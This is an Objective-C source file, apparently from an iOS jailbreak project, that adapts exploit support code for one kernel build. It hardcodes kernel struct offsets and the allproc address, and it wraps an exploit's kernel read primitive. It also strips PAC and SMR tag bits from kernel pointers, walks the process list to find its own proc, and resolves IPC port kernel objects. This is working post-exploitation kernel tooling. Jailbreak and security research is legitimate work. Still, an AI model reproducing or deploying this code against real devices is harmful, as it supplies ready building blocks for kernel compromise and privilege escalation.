// Adapted from Revealer-team/Terminus commit 0d8a848, demo/app/rc_compat.
// GPL-3.0; see EagleSources/licenses/LICENSE_Terminus_GPL3.txt.
#import "EagleTerminusLegacyRCCompat.h"

// 24B156 static address of allproc (kernel __DATA).  Runtime address is
// static + slide.  Obtained from the XPF-resolved symbol table on device:
// runtime 0xfffffff050758200 - slide 0x45a98000 = 0xfffffff00acc0200.
#define RC_ALLPROC_STATIC 0xfffffff00acc0200ULL

// 39-bit kernel VA canonicalization used across the exploit (data-PAC bits
// live above bit 38).
#define RC_KPTR_MASK 0x7FFFFFFFFFULL
#define RC_KPTR_HIGH 0xFFFFFF8000000000ULL

rc_system_info_t gSystemInfo;

static BOOL RCKernelPtr(uint64_t v)
{
    if (!v || (v >> 48) != 0xffff) return NO;
    uint64_t top = v >> 32;
    return top >= 0xffffffc0 && top <= 0xfffffff0;
}

void rc_compat_init(uint64_t slide)
{
    memset(&gSystemInfo, 0, sizeof(gSystemInfo));
    gSystemInfo.kernelConstant.slide = slide;
    gSystemInfo.kernelSymbol.allproc = RC_ALLPROC_STATIC;

    // struct proc (24B156; task = proc + sizeof(proc) since iOS 16)
    gSystemInfo.kernelStruct.proc.pid = 0x60;
    gSystemInfo.kernelStruct.proc.struct_size = 0x768;

    // struct task
    gSystemInfo.kernelStruct.task.itk_space = 0x310;
    gSystemInfo.kernelStruct.task.map = 0x28;
    gSystemInfo.kernelStruct.task.threads = 0x50;
    gSystemInfo.kernelStruct.task.exc_guard = 0x5ec;

    // struct _vm_map / pmap
    gSystemInfo.kernelStruct.vm_map.pmap = 0x58;
    gSystemInfo.kernelStruct.pmap.ttep = 0x08;

    // IPC object path (27.2.1): space.is_table 0x48 (SMR), entry ie_object 0,
    // entry stride 0x18, port.ip_kobject 0x50; name index = name >> 8.
    gSystemInfo.kernelStruct.ipc_space.table = 0x48;
    gSystemInfo.kernelStruct.ipc_entry.object = 0x00;
    gSystemInfo.kernelStruct.ipc_entry.struct_size = 0x18;
    gSystemInfo.kernelStruct.ipc_port.kobject = 0x50;
}

int kreadbuf(uint64_t va, void *out, size_t len)
{
    return krw_kreadbuf(va, out, len);
}

uint64_t kread64(uint64_t va)
{
    uint64_t v = 0;
    krw_kreadbuf(va, &v, sizeof(v));
    return v;
}

uint32_t kread32(uint64_t va)
{
    uint32_t v = 0;
    krw_kreadbuf(va, &v, sizeof(v));
    return v;
}

uint8_t kread8(uint64_t va)
{
    uint8_t v = 0;
    krw_kreadbuf(va, &v, sizeof(v));
    return v;
}

uint16_t kread16(uint64_t va)
{
    uint16_t v = 0;
    krw_kreadbuf(va, &v, sizeof(v));
    return v;
}

uint64_t kread_ptr(uint64_t va)
{
    uint64_t v = kread64(va);
    if (!v) return 0;
    return (v & RC_KPTR_MASK) | RC_KPTR_HIGH;
}

// SMR (safe memory reclamation) pointer reconstruction, matching the kernel's
// two tag bits above the 39-bit VA: bits = smrBase << (62 - T1SZ_BOOT) with
// smrBase = 2 (iOS 16.3+) and T1SZ_BOOT = 25.
uint64_t kread_smrptr(uint64_t va)
{
    uint64_t value = kread_ptr(va);
    const uint64_t bits = 2ULL << 37;
    uint64_t case1 = 0xFFFFFFFFFFFFC000ULL & ~bits;
    uint64_t case2 = 0xFFFFFFFFFFFFFFE0ULL & ~bits;
    if ((value & bits) == 0) {
        if (value) value = (value & case1) | bits;
    } else {
        value = (value & case2) | bits;
    }
    return value;
}

// Additive checked 64-bit read: exposes the status that kread64() discards.
// Built on kreadbuf (which preserves krw_kreadbuf's status) rather than calling
// krw_kreadbuf again, so the carrier read is not duplicated.  Follows the same
// contract as darksword.h's ds_kread64_checked: *out is left unchanged on
// failure, so a successfully read zero is distinct from a failed read.
// Returns 0 on success, non-zero on failure.  Existing wrappers are untouched.
int terminus_kread64_checked(uint64_t va, uint64_t *out)
{
    if (!out) return -1;
    uint64_t value = 0;
    int status = kreadbuf(va, &value, sizeof(value));
    if (status != 0) return status;
    *out = value;
    return 0;
}

// The app has no page-table walk; kread/kwrite report unmapped addresses
// themselves.  Keep the call sites' canonical-range guard meaningful.
uint64_t kvtophys(uint64_t va)
{
    return RCKernelPtr(va) ? va : 0;
}

uint64_t proc_task(uint64_t proc)
{
    if (!proc) return 0;
    return proc + ksizeof(proc);
}

// Our own proc is near the HEAD of allproc (LIST_INSERT_HEAD), so this walk is
// short.  A single 8-byte-aligned read covers p_list.le_next (0x0) and p_pid
// (0x60); retries absorb transient carrier failures.
uint64_t proc_self(void)
{
    static uint64_t cached = 0;
    if (cached) return cached;
    uint64_t allproc = ksymbol(allproc);
    if (!allproc) return 0;
    uint32_t want = (uint32_t)getpid();
    uint64_t cur = kread_ptr(allproc);
    for (int i = 0; cur && i < 4096; i++) {
        uint8_t buf[0x68];
        BOOL got = NO;
        for (int t = 0; t < 3 && !got; t++) {
            got = kreadbuf(cur, buf, sizeof(buf)) == 0;
            if (!got) usleep(50000);
        }
        if (!got) break;
        uint64_t next = 0;
        memcpy(&next, buf, 8);
        uint32_t pid = 0;
        memcpy(&pid, buf + gSystemInfo.kernelStruct.proc.pid, 4);
        if (pid == want) {
            cached = cur;
            return cached;
        }
        if (!next || next == cur) break;
        cur = next;
    }
    return 0;
}

uint64_t task_self(void)
{
    return proc_task(proc_self());
}

uint64_t task_get_ipc_port_object(uint64_t task, mach_port_t port)
{
    if (!task || port == MACH_PORT_NULL) return 0;
    uint64_t space = kread_ptr(task + koffsetof(task, itk_space));
    if (!RCKernelPtr(space)) return 0;
    uint64_t table = kread_smrptr(space + koffsetof(ipc_space, table));
    if (!RCKernelPtr(table)) return 0;
    uint64_t entry = table +
        ksizeof(ipc_entry) * ((uint64_t)(uint32_t)port >> 8);
    uint64_t object = kread_ptr(entry + koffsetof(ipc_entry, object));
    if (!RCKernelPtr(object)) return 0;
    return object;
}

uint64_t task_get_ipc_port_kobject(uint64_t task, mach_port_t port)
{
    uint64_t object = task_get_ipc_port_object(task, port);
    if (!object) return 0;
    return kread_ptr(object + koffsetof(ipc_port, kobject));
}

void jbinfo_initialize_boot_constants(void) {}
void libjailbreak_translation_init(void) {}
